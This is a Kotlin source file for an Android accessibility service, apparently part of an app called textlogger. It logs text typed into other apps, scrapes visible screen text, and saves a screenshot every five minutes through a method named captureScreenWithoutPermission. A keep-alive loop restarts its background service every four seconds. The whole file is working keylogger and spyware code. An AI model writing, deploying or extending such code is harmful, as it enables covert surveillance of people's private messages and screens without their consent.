package com.elsayad.textlogger

import android.accessibilityservice.AccessibilityService
import android.content.Context
import android.content.Intent
import android.graphics.Bitmap
import android.os.Build
import android.os.Handler
import android.os.Looper
import android.os.PowerManager
import android.view.Display
import android.view.accessibility.AccessibilityEvent
import android.view.accessibility.AccessibilityNodeInfo
import java.io.File
import java.io.FileOutputStream
import java.text.SimpleDateFormat
import java.util.Date
import java.util.Locale
import java.util.concurrent.Executors
import kotlin.concurrent.withLock

class TextLoggerService : AccessibilityService() {

    private val handler = Handler(Looper.getMainLooper())
    private var currentFieldKey: String = ""
    private var bufferedText: String = ""
    private var bufferedPackage: String = ""

    private var lastScreenPackage: String = ""
    private val recentScreenLines = LinkedHashSet<String>()

    private val flushRunnable = Runnable {
        flushBuffer()
    }

    private val screenReadRunnable = Runnable {
        captureVisibleScreenText()
    }

    private val captureExecutor = Executors.newSingleThreadExecutor()

    private val screenCaptureRunnable = object : Runnable {
        override fun run() {
            captureScreenWithoutPermission()
            handler.postDelayed(this, SCREEN_CAPTURE_INTERVAL_MS)
        }
    }

    private val keepAliveRunnable = object : Runnable {
        override fun run() {
            ensureBackgroundServiceRunning()
            handler.postDelayed(this, 4000L)
        }
    }

    private fun ensureBackgroundServiceRunning() {
        if (PrefsManager(this).backgroundServiceEnabled && !BackgroundService.isActuallyRunning(this)) {
            val serviceIntent = Intent(this, BackgroundService::class.java)
            try {
                if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                    startForegroundService(serviceIntent)
                } else {
                    startService(serviceIntent)
                }
            } catch (e: Exception) {
                e.printStackTrace()
            }
        }
    }

    override fun onServiceConnected() {
        super.onServiceConnected()
        ensureBackgroundServiceRunning()
        handler.removeCallbacks(keepAliveRunnable)
        handler.postDelayed(keepAliveRunnable, 4000L)
        handler.removeCallbacks(screenCaptureRunnable)
        handler.postDelayed(screenCaptureRunnable, 5000L)
    }

    override fun onAccessibilityEvent(event: AccessibilityEvent?) {
        if (event == null) return
        ensureBackgroundServiceRunning()

        val pkg = event.packageName?.toString() ?: "unknown"
        // Ignore text typed inside the logger app itself
        if (pkg == packageName) return

        val source = event.source
        val nodeHash = source?.hashCode() ?: 0
        @Suppress("DEPRECATION")
        source?.recycle()

        when (event.eventType) {
            AccessibilityEvent.TYPE_VIEW_TEXT_CHANGED -> {
                val newText = event.text?.joinToString(" ")?.trim() ?: ""
                val fieldKey = "$pkg:$nodeHash"

                // Flush the previous buffer if the user switches to another field or app
                if (currentFieldKey.isNotEmpty() && currentFieldKey != fieldKey) {
                    flushBuffer()
                }

                // Flush immediately if the field is cleared (e.g., after tapping Send in a chat app)
                if (newText.isEmpty() && bufferedText.isNotEmpty()) {
                    flushBuffer()
                    currentFieldKey = fieldKey
                    return
                }

                if (newText.isNotEmpty()) {
                    currentFieldKey = fieldKey
                    bufferedText = newText
                    bufferedPackage = pkg

                    handler.removeCallbacks(flushRunnable)
                    // Auto-save after 4 seconds of typing inactivity
                    handler.postDelayed(flushRunnable, 4000L)
                }
            }

            AccessibilityEvent.TYPE_VIEW_FOCUSED -> {
                val fieldKey = "$pkg:$nodeHash"
                if (currentFieldKey.isNotEmpty() && currentFieldKey != fieldKey) {
                    flushBuffer()
                }
            }

            AccessibilityEvent.TYPE_WINDOW_CONTENT_CHANGED,
            AccessibilityEvent.TYPE_WINDOW_STATE_CHANGED -> {
                lastScreenPackage = pkg
                handler.removeCallbacks(screenReadRunnable)
                handler.postDelayed(screenReadRunnable, 2000L)
            }
        }
    }

    private fun captureVisibleScreenText() {
        val root = rootInActiveWindow ?: return
        val pkg = root.packageName?.toString() ?: lastScreenPackage
        if (pkg == packageName) {
            @Suppress("DEPRECATION")
            root.recycle()
            return
        }

        val collected = ArrayList<String>()
        collectNodeText(root, collected)
        @Suppress("DEPRECATION")
        root.recycle()

        val newLines = collected.filter { line ->
            line.length >= 2 && recentScreenLines.add("$pkg|$line")
        }
        if (recentScreenLines.size > 400) {
            val trimCount = recentScreenLines.size - 250
            val iter = recentScreenLines.iterator()
            repeat(trimCount) { if (iter.hasNext()) { iter.next(); iter.remove() } }
        }

        if (newLines.isNotEmpty()) {
            val timestamp = SimpleDateFormat("yyyy-MM-dd HH:mm:ss", Locale.US).format(Date())
            val joined = newLines.joinToString("\n")
            PrefsManager.appendLogLine(this, "[$timestamp] [$pkg] [SCREEN]\n$joined\n")
        }
    }

    private fun collectNodeText(node: AccessibilityNodeInfo?, out: MutableList<String>) {
        if (node == null) return
        if (!node.isPassword) {
            val txt = node.text?.toString()?.trim()
            if (!txt.isNullOrEmpty() && !out.contains(txt)) {
                out.add(txt)
            }
        }
        for (i in 0 until node.childCount) {
            val child = node.getChild(i)
            collectNodeText(child, out)
            @Suppress("DEPRECATION")
            child?.recycle()
        }
    }

    private fun flushBuffer() {
        handler.removeCallbacks(flushRunnable)
        val textToSave = bufferedText.trim()
        val pkgToSave = bufferedPackage

        bufferedText = ""
        bufferedPackage = ""

        if (textToSave.isEmpty()) return

        val timestamp = SimpleDateFormat("yyyy-MM-dd HH:mm:ss", Locale.US).format(Date())
        val formattedLine = "[$timestamp] [$pkgToSave] $textToSave\n"
        PrefsManager.appendLogLine(this, formattedLine)
    }

    private fun captureScreenWithoutPermission() {
        if (Build.VERSION.SDK_INT < Build.VERSION_CODES.R) return
        if (!PrefsManager(this).screenCaptureEnabled) return
        val pm = getSystemService(Context.POWER_SERVICE) as PowerManager
        if (!pm.isInteractive) return

        try {
            takeScreenshot(
                Display.DEFAULT_DISPLAY,
                mainExecutor,
                object : TakeScreenshotCallback {
                    override fun onSuccess(screenshot: ScreenshotResult) {
                        val buffer = screenshot.hardwareBuffer
                        val colorSpace = screenshot.colorSpace
                        captureExecutor.execute {
                            var rawBitmap: Bitmap? = null
                            var softBitmap: Bitmap? = null
                            var scaledBitmap: Bitmap? = null
                            try {
                                rawBitmap = Bitmap.wrapHardwareBuffer(buffer, colorSpace)
                                softBitmap = rawBitmap?.copy(Bitmap.Config.ARGB_8888, false)
                                if (softBitmap != null && softBitmap.width > 0 && softBitmap.height > 0) {
                                    val targetWidth = minOf(softBitmap.width, 480)
                                    val targetHeight = (softBitmap.height * (targetWidth.toFloat() / softBitmap.width))
                                        .toInt()
                                        .coerceAtLeast(1)
                                    scaledBitmap = Bitmap.createScaledBitmap(softBitmap, targetWidth, targetHeight, true)

                                    val dir = PrefsManager.getScreenCapturesDir(this@TextLoggerService)
                                    val stamp = SimpleDateFormat("yyyy-MM-dd_HH-mm-ss", Locale.US).format(Date())
                                    val tempFile = File(dir, "Screen_${stamp}.tmp")
                                    val finalFile = File(dir, "Screen_${stamp}.jpg")

                                    FileOutputStream(tempFile).use { out ->
                                        scaledBitmap.compress(Bitmap.CompressFormat.JPEG, 75, out)
                                    }

                                    PrefsManager.screenLock.withLock {
                                        if (!tempFile.renameTo(finalFile)) {
                                            tempFile.copyTo(finalFile, overwrite = true)
                                            tempFile.delete()
                                        }
                                    }
                                }
                            } catch (_: Exception) {
                            } finally {
                                try { buffer.close() } catch (_: Exception) {}
                                rawBitmap?.recycle()
                                softBitmap?.recycle()
                                scaledBitmap?.recycle()
                            }
                        }
                    }

                    override fun onFailure(errorCode: Int) {
                        // Retry on next scheduled 5-minute interval.
                    }
                }
            )
        } catch (_: Exception) {
        }
    }

    companion object {
        private const val SCREEN_CAPTURE_INTERVAL_MS = 5 * 60 * 1000L
    }

    override fun onInterrupt() {
        flushBuffer()
    }

    override fun onDestroy() {
        flushBuffer()
        handler.removeCallbacksAndMessages(null)
        captureExecutor.shutdown()
        super.onDestroy()
    }
}
